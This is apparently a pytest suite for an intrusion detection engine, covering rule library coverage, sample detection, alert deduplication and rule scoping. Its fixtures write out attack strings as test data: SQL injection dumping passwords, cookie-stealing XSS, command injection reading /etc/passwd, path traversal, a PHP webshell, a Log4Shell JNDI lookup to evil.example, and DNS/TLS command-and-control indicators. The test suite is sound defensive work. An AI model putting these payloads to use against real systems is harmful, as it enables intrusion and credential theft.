"""IDS engine: builtin library coverage, sample detection, dedup and orchestration."""
from __future__ import annotations

from types import SimpleNamespace

from sqlalchemy import select

from app.core import SessionLocal, event_bus, utcnow
from app.models.alert import Alert
from app.models.signature import IdsRule
from app.models.traffic import DnsRecord, TlsSession

CATEGORIES = {
    "sqli", "xss", "rce", "path_traversal", "webshell", "exploit",
    "malicious_ua", "trojan", "c2", "scan", "brute_force",
}


def make_flow(flow_id=9001, http=None, **over):
    base = dict(
        id=flow_id,
        flow_key="test-flow-" + str(flow_id),
        src_ip="10.0.0.5",
        src_port=50000,
        dst_ip="10.0.0.10",
        dst_port=80,
        protocol="TCP",
        app_protocol="HTTP",
        direction="inbound",
        http=http,
        meta={},
        pcap_file_id=None,
        probe_id="probe-1",
        dst_asset_id=None,
        src_asset_id=None,
        alert_count=0,
        risk_score=0.0,
        start_time=utcnow(),
    )
    base.update(over)
    return SimpleNamespace(**base)


def _alerts_for(db, flow_id):
    db.expire_all()
    return list(db.scalars(select(Alert).where(Alert.flow_id == flow_id, Alert.source == "ids")).all())


# ---------------------------------------------------------------------------
# builtin library
# ---------------------------------------------------------------------------
def test_builtin_ids_library_coverage(client, viewer_headers):
    resp = client.get("/api/v1/detection/ids-rules", params={"page_size": 200, "is_builtin": True}, headers=viewer_headers)
    assert resp.status_code == 200
    body = resp.json()
    assert body["total"] >= 60
    items = body["items"]
    assert all(it["is_builtin"] for it in items)
    assert all(it["source"] == "builtin" for it in items)
    sids = [it["sid"] for it in items]
    assert len(set(sids)) == len(sids)
    cats = {it["category"] for it in items}
    assert CATEGORIES <= cats, "missing categories: " + str(CATEGORIES - cats)
    assert {"http", "dns", "tls", "generic", "any"} <= {it["protocol"] for it in items}
    severities = {it["severity"] for it in items}
    assert severities <= {"info", "low", "medium", "high", "critical"}
    assert "high" in severities or "critical" in severities
    with_cve = [it for it in items if it.get("cve")]
    with_mitre = [it for it in items if it.get("mitre_tactic") and it.get("mitre_technique")]
    assert len(with_cve) >= 10
    assert len(with_mitre) >= 60
    # filters work
    sqli = client.get("/api/v1/detection/ids-rules", params={"category": "sqli", "page_size": 100}, headers=viewer_headers).json()
    assert sqli["total"] >= 5
    q_resp = client.get("/api/v1/detection/ids-rules", params={"q": "CVE-2021-44228"}, headers=viewer_headers).json()
    assert q_resp["total"] >= 1
    # default sort by sid ascending
    assert [it["sid"] for it in items] == sorted([it["sid"] for it in items])


def test_builtin_signature_packages_active(client, viewer_headers):
    status = client.get("/api/v1/signatures/status", headers=viewer_headers)
    assert status.status_code == 200
    body = status.json()
    assert body["ids"]["version"].endswith("-builtin")
    assert body["av"]["version"].endswith("-builtin")
    assert body["ids"]["rule_count"] >= 60
    assert body["av"]["rule_count"] >= 30
    assert body["app"]["version"].endswith("-builtin")
    assert body["app"]["rule_count"] >= 93
    assert len(body["active_packages"]) == 3
    kinds = {p["kind"] for p in body["active_packages"]}
    assert kinds == {"ips", "av", "app"}
    for p in body["active_packages"]:
        assert p["status"] == "active"
        assert p["source"] == "builtin"
        assert "file_path" not in p


# ---------------------------------------------------------------------------
# detection semantics
# ---------------------------------------------------------------------------
def test_sqli_detected_and_alert_generated(client, db_session):
    from app.domains.detection import service

    flow = make_flow(
        9001,
        http={
            "request": {
                "method": "GET",
                "uri": "/product?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--",
                "host": "shop.local",
                "headers": {"User-Agent": "Mozilla/5.0 (X11; Linux x86_64)", "Accept": "text/html"},
            },
            "response": {"status_code": 200, "headers": {"Content-Type": "text/html"}},
        },
    )
    matches, created, updated = service.run_ids(db_session, flow=flow)
    assert matches, "SQL injection should match at least one builtin rule"
    assert created >= 1
    assert any(m.rule.category == "sqli" for m in matches)
    db_session.commit()
    alerts = _alerts_for(db_session, 9001)
    assert len(alerts) == created
    a = alerts[0]
    assert a.source == "ids" and a.engine == "ids"
    assert a.rule_sid and a.rule_id is not None
    assert a.severity in {"info", "low", "medium", "high", "critical"}
    assert a.dedup_key and a.dedup_key.startswith("ids:")
    ev = a.evidence
    assert ev["rule_sid"] == a.rule_sid
    assert ev["matched_field"].startswith("http.")
    assert ev["matched_value"]
    assert len(ev["matched_value"]) <= 650

    # re-running within the dedup window merges instead of duplicating
    matches2, created2, updated2 = service.run_ids(db_session, flow=flow)
    assert created2 == 0
    assert updated2 == len(matches2)
    db_session.commit()
    alerts2 = _alerts_for(db_session, 9001)
    assert len(alerts2) == len(alerts)
    assert any(a2.hit_count >= 2 for a2 in alerts2)


def test_xss_rce_traversal_webshell_detected(client, db_session):
    from app.domains.detection import service

    samples = [
        (
            9101,
            {
                "request": {
                    "method": "POST",
                    "uri": "/comment",
                    "host": "blog.local",
                    "headers": {"User-Agent": "Mozilla/5.0", "Content-Type": "application/x-www-form-urlencoded"},
                    "body": "content=<script>alert(document.cookie)</script>&post=1",
                },
                "response": {"status_code": 200, "headers": {"Content-Type": "text/html"}},
            },
            "xss",
        ),
        (
            9102,
            {
                "request": {
                    "method": "GET",
                    "uri": "/ping?host=127.0.0.1;cat%20/etc/passwd&x=1",
                    "host": "tools.local",
                    "headers": {"User-Agent": "Mozilla/5.0"},
                },
                "response": {"status_code": 200, "headers": {"Content-Type": "text/plain"}},
            },
            "rce",
        ),
        (
            9103,
            {
                "request": {
                    "method": "GET",
                    "uri": "/download?file=../../../../etc/passwd",
                    "host": "files.local",
                    "headers": {"User-Agent": "Mozilla/5.0"},
                },
                "response": {"status_code": 200, "headers": {"Content-Type": "application/octet-stream"}},
            },
            "path_traversal",
        ),
        (
            9104,
            {
                "request": {
                    "method": "POST",
                    "uri": "/uploads/shell.php",
                    "host": "www.local",
                    "headers": {"User-Agent": "Mozilla/5.0", "Content-Type": "application/x-www-form-urlencoded"},
                    "body": "pass=eval($_POST['cmd']);",
                },
                "response": {"status_code": 200, "headers": {"Content-Type": "text/html"}},
            },
            "webshell",
        ),
    ]
    for flow_id, http, expect_cat in samples:
        flow = make_flow(flow_id, http=http)
        matches, created, _ = service.run_ids(db_session, flow=flow)
        cats = {m.rule.category for m in matches}
        assert matches, "expected " + expect_cat + " hit"
        assert expect_cat in cats, "expected " + expect_cat + " in " + str(cats)
        assert created >= 1
    db_session.commit()
    for flow_id in (9101, 9102, 9103, 9104):
        assert _alerts_for(db_session, flow_id), "alert missing for flow " + str(flow_id)


def test_malicious_user_agent_and_exploit_detected(client, db_session):
    from app.domains.detection import service

    flow = make_flow(
        9201,
        http={
            "request": {
                "method": "GET",
                "uri": "/admin",
                "host": "target.local",
                "headers": {"User-Agent": "sqlmap/1.7.2#stable (https://sqlmap.org)"},
            },
            "response": {"status_code": 403, "headers": {"Content-Type": "text/html"}},
        },
    )
    matches, created, _ = service.run_ids(db_session, flow=flow)
    assert any(m.rule.category == "malicious_ua" for m in matches)
    assert created >= 1

    log4j = make_flow(
        9202,
        http={
            "request": {
                "method": "GET",
                "uri": "/api/search?q=" + "%24%7Bjndi%3Aldap%3A%2F%2Fevil.example%2Fa%7D",
                "host": "vuln.local",
                "headers": {"User-Agent": "Mozilla/5.0"},
            },
            "response": {"status_code": 200, "headers": {"Content-Type": "application/json"}},
        },
    )
    # encoded JNDI payload is covered by URL-encoded rules as well; also send a raw header form
    log4j.http["request"]["headers"]["X-Api-Version"] = "$" + "{jndi:ldap://evil.example/a}"
    matches2, created2, _ = service.run_ids(db_session, flow=log4j)
    assert any(m.rule.category == "exploit" for m in matches2), [m.rule.sid for m in matches2]
    assert created2 >= 1
    db_session.commit()


def test_normal_traffic_not_flagged(client, db_session):
    from app.domains.detection import service

    normal_flows = [
        make_flow(
            9301,
            http={
                "request": {
                    "method": "GET",
                    "uri": "/index.html?page=2&sort=name",
                    "host": "www.example.com",
                    "headers": {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36", "Accept": "text/html"},
                },
                "response": {"status_code": 200, "headers": {"Content-Type": "text/html; charset=utf-8"}},
            },
        ),
        make_flow(
            9302,
            http={
                "request": {
                    "method": "POST",
                    "uri": "/login",
                    "host": "www.example.com",
                    "headers": {"User-Agent": "Mozilla/5.0", "Content-Type": "application/x-www-form-urlencoded"},
                    "body": "username=alice&password=correct-horse-battery&remember=1",
                },
                "response": {"status_code": 302, "headers": {"Content-Type": "text/html", "Location": "/dashboard"}},
            },
        ),
        make_flow(
            9303,
            http={
                "request": {
                    "method": "GET",
                    "uri": "/static/app.js?v=1.2.3",
                    "host": "cdn.example.com",
                    "headers": {"User-Agent": "Mozilla/5.0", "Referer": "https://www.example.com/"},
                },
                "response": {"status_code": 200, "headers": {"Content-Type": "application/javascript"}},
            },
        ),
    ]
    for flow in normal_flows:
        matches, created, _ = service.run_ids(db_session, flow=flow)
        assert matches == [], [(m.rule.sid, m.rule.name, m.matched_value) for m in matches]
        assert created == 0
    db_session.commit()
    for fid in (9301, 9302, 9303):
        assert _alerts_for(db_session, fid) == []


def test_disabled_rule_and_disabled_engine_skip(client, db_session, users, admin_headers):
    from app.domains.detection import service

    rule = db_session.scalar(select(IdsRule).where(IdsRule.sid == "100002"))
    assert rule is not None and rule.enabled
    flow = make_flow(
        9401,
        http={"request": {"method": "GET", "uri": "/item?id=1' OR '1'='1", "host": "x.local", "headers": {"User-Agent": "Mozilla/5.0"}}, "response": {"status_code": 200, "headers": {"Content-Type": "text/html"}}},
    )
    rule.enabled = False
    db_session.commit()
    matches, created, _ = service.run_ids(db_session, flow=flow)
    assert matches == [] and created == 0
    rule.enabled = True
    db_session.commit()
    matches, created, _ = service.run_ids(db_session, flow=flow)
    assert any(m.rule.sid == "100002" for m in matches)
    assert created >= 1
    db_session.commit()
    # disable the engine
    resp = client.patch("/api/v1/detection/engines/ids", json={"enabled": False}, headers=admin_headers)
    assert resp.status_code == 200
    assert resp.json()["status"] == "disabled"
    matches, created, _ = service.run_ids(db_session, flow=make_flow(9402, http=flow.http))
    assert matches == [] and created == 0
    assert _alerts_for(db_session, 9401), "alert from enabled phase should exist"
    # re-enable
    resp = client.patch("/api/v1/detection/engines/ids", json={"enabled": True}, headers=admin_headers)
    assert resp.status_code == 200


def test_dns_long_subdomain_and_tls_c2_detected(client, db_session):
    from app.domains.detection import service

    dns = SimpleNamespace(
        id=7001, flow_id=9501, probe_id="p1", src_ip="10.0.0.5", src_port=5353, dst_ip="8.8.8.8", dst_port=53,
        query_name="a7f3k9x2m8q1w6e4r0t5y7u2i9o3p6d8k1j5h7g2f4s6a8z0x2c4v.sub.evil-c2.example",
        query_type="A", query_class="IN", answers=["203.0.113.9"], response_code="NOERROR",
    )
    matches, created, _ = service.run_ids(db_session, dns_records=[dns])
    assert any(m.rule.protocol in ("dns", "any") for m in matches), [m.rule.sid for m in matches]
    assert any(m.rule.category in ("trojan", "c2") for m in matches)
    assert created >= 1
    alert = db_session.scalar(select(Alert).where(Alert.source == "ids", Alert.dedup_key.like("ids:%")))
    assert alert is not None
    assert alert.dns_record_id == 7001
    assert alert.src_ip == "10.0.0.5"

    tls = SimpleNamespace(
        id=8001, flow_id=9601, probe_id="p1", src_ip="10.0.0.7", src_port=44321, dst_ip="203.0.113.50", dst_port=443,
        sni="update-check.example", cert_subject="CN=Major Cobalt Strike,O=Unknown", cert_issuer="CN=Major Cobalt Strike",
        ja3="72a589da586844d7f0818ce684948eea", ja3s=None, ja4=None, ja4s=None, tls_version="TLSv1.2",
        cipher_suite="TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384", alpn=["h2"],
    )
    matches2, created2, _ = service.run_ids(db_session, tls_sessions=[tls])
    assert any(m.rule.category == "c2" for m in matches2), [m.rule.sid for m in matches2]
    assert created2 >= 1
    db_session.commit()


def test_rule_match_scope_respected(client, db_session):
    from app.domains.detection import service
    from app.domains.detection import ids_engine

    markers = []
    base = dict(
        name="scope test rule", severity="high", protocol="http", pattern_type="contains",
        pattern="SCOPE-MARKER-42", alert_type="scope_test", category="sqli",
    )
    # Only POST to /admin with the X-Evil header
    rule = IdsRule(
        sid="199001", source="custom", is_builtin=False, version=1,
        match={"methods": ["POST"], "path": "/admin", "headers": {"X-Evil": "1"}}, **base,
    )
    ctx_wrong_method = ids_engine.build_context(flow=make_flow(9701, http={"request": {"method": "GET", "uri": "/admin?q=SCOPE-MARKER-42", "headers": {"X-Evil": "1"}}}))
    assert ids_engine.scan_rules([rule], ctx_wrong_method) == []
    ctx_wrong_path = ids_engine.build_context(flow=make_flow(9702, http={"request": {"method": "POST", "uri": "/other?q=SCOPE-MARKER-42", "headers": {"X-Evil": "1"}}}))
    assert ids_engine.scan_rules([rule], ctx_wrong_path) == []
    ctx_wrong_hdr = ids_engine.build_context(flow=make_flow(9703, http={"request": {"method": "POST", "uri": "/admin?q=SCOPE-MARKER-42", "headers": {"X-Evil": "0"}}}))
    assert ids_engine.scan_rules([rule], ctx_wrong_hdr) == []
    ctx_hit = ids_engine.build_context(flow=make_flow(9704, http={"request": {"method": "POST", "uri": "/admin", "headers": {"X-Evil": "1"}, "body": "v=SCOPE-MARKER-42"}}))
    hits = ids_engine.scan_rules([rule], ctx_hit)
    assert len(hits) == 1 and hits[0].rule.sid == "199001"

    # request/response direction scoping
    resp_rule = IdsRule(
        sid="199002", source="custom", is_builtin=False, version=1,
        match={"direction": "response"}, **{**base, "pattern": "RESP-MARKER-7"},
    )
    ctx = ids_engine.build_context(flow=make_flow(9705, http={"request": {"method": "GET", "uri": "/", "body": "RESP-MARKER-7"}, "response": {"status_code": 200, "body": "safe"}}))
    assert ids_engine.scan_rules([resp_rule], ctx) == []
    ctx2 = ids_engine.build_context(flow=make_flow(9706, http={"request": {"method": "GET", "uri": "/"}, "response": {"status_code": 200, "body": "contains RESP-MARKER-7 here"}}))
    assert len(ids_engine.scan_rules([resp_rule], ctx2)) == 1

    # regex / exact / prefix / suffix
    rx = IdsRule(sid="199003", source="custom", is_builtin=False, version=1, name="rx", severity="low", protocol="http", pattern_type="regex", pattern=r"token=\d{6,}", match={})
    ctx3 = ids_engine.build_context(flow=make_flow(9707, http={"request": {"method": "GET", "uri": "/x?token=123456789"}}))
    assert len(ids_engine.scan_rules([rx], ctx3)) == 1
    ex = IdsRule(sid="199004", source="custom", is_builtin=False, version=1, name="ex", severity="low", protocol="http", pattern_type="exact", pattern="/exact-path", match={})
    ctx4 = ids_engine.build_context(flow=make_flow(9708, http={"request": {"method": "GET", "uri": "/exact-path"}}))
    assert len(ids_engine.scan_rules([ex], ctx4)) == 1
    ctx5 = ids_engine.build_context(flow=make_flow(9709, http={"request": {"method": "GET", "uri": "/exact-path/more"}}))
    assert ids_engine.scan_rules([ex], ctx5) == []
    pf = IdsRule(sid="199005", source="custom", is_builtin=False, version=1, name="pf", severity="low", protocol="http", pattern_type="prefix", pattern="/prefix-", match={})
    ctx6 = ids_engine.build_context(flow=make_flow(9710, http={"request": {"method": "GET", "uri": "/prefix-abc"}}))
    assert len(ids_engine.scan_rules([pf], ctx6)) == 1
    sf = IdsRule(sid="199006", source="custom", is_builtin=False, version=1, name="sf", severity="low", protocol="http", pattern_type="suffix", pattern=".php", match={})
    ctx7 = ids_engine.build_context(flow=make_flow(9711, http={"request": {"method": "GET", "uri": "/upload/shell.php"}}))
    assert len(ids_engine.scan_rules([sf], ctx7)) == 1


def test_flow_event_triggers_orchestrator(client, users):
    payload = {
        "flow": {
            "id": 9801,
            "flow_key": "orch-test-1",
            "src_ip": "192.0.2.10",
            "src_port": 40000,
            "dst_ip": "192.0.2.20",
            "dst_port": 80,
            "protocol": "TCP",
            "app_protocol": "HTTP",
            "direction": "inbound",
            "http": {
                "request": {"method": "GET", "uri": "/search?q=<script>alert(1)</script>", "host": "portal.local", "headers": {"User-Agent": "Mozilla/5.0"}},
                "response": {"status_code": 200, "headers": {"Content-Type": "text/html"}},
            },
            "meta": {},
        },
        "flow_id": 9801,
    }
    event_bus.emit("flow.created", payload)
    db = SessionLocal()
    try:
        alerts = list(db.scalars(select(Alert).where(Alert.flow_id == 9801, Alert.source == "ids")).all())
        assert alerts, "orchestrator did not create an alert for flow.created"
        assert any(a.rule_sid for a in alerts)
        assert any("xss" in (a.tags or []) for a in alerts)
    finally:
        db.close()


def test_dns_event_triggers_orchestrator(client, users):
    event_bus.emit(
        "dns.created",
        {
            "dns_record_id": 9901,
            "query_name": "kj3h4g5f6d7s8a9q0w1e2r3t4y5u6i7o8p9z0x1c2v3b4n5m6.evil.example",
            "query_type": "TXT",
            "src_ip": "192.0.2.30",
            "src_port": 55555,
            "dst_ip": "192.0.2.53",
            "dst_port": 53,
            "answers": ["x"],
            "flow_id": 9902,
        },
    )
    db = SessionLocal()
    try:
        alerts = list(db.scalars(select(Alert).where(Alert.dns_record_id == 9901, Alert.source == "ids")).all())
        assert alerts, "orchestrator did not create an alert for dns.created"
    finally:
        db.close()
